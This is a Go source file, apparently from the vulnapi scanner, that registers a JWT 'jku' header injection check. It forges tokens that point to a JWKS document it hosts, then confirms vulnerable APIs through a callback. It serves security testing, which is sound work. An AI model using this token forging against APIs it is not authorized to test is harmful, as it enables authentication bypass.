// Package jkuinjection runs jwtop's jku header injection as a vulnapi check,
// confirmed through the callback endpoint.
package jkuinjection

import (
	"encoding/json"
	"errors"

	jkuinjection "github.com/cerberauth/jwtop/jwt/crack/checks/jku_injection"
	"github.com/cerberauth/jwtop/jwt/exploit"
	"github.com/cerberauth/vulnapi/scan"
	"github.com/cerberauth/vulnapi/scan/broken_authentication/jwt/callbackcheck"
	jwtlib "github.com/golang-jwt/jwt/v5"
)

var Def = jkuinjection.Def

var Check = callbackcheck.New(jkuinjection.Check, callbackcheck.Injection{
	Header:      "jku",
	Path:        "/.well-known/jwks.json",
	ContentType: "application/json",
	Forge:       forge,
})

func forge(token string, method jwtlib.SigningMethod, key any, keyURL string) (string, []byte, error) {
	forged, err := exploit.JKUInjectionWithKey(token, method, key, keyURL)
	if err != nil {
		return "", nil, err
	}

	// jwtop builds the JWK of the key: take it from a jwk injection
	embedded, err := exploit.JWKInjectionWithKey(token, method, key)
	if err != nil {
		return "", nil, err
	}
	var header struct {
		JWK map[string]string `json:"jwk"`
	}
	if err := callbackcheck.TokenHeader(embedded, &header); err != nil {
		return "", nil, err
	}
	if header.JWK == nil {
		return "", nil, errors.New("no jwk in the forged token")
	}
	header.JWK["kid"] = exploit.DefaultJKUInjectionKid

	document, err := json.Marshal(map[string]any{"keys": []map[string]string{header.JWK}})
	return forged, document, err
}

// Registrations declares the check to the scans.
var Registrations = []scan.Registration{{Check: Check, Targets: scan.KindAPI, Auth: scan.AuthJWT, Aliases: []string{"jkuinjection"}}}
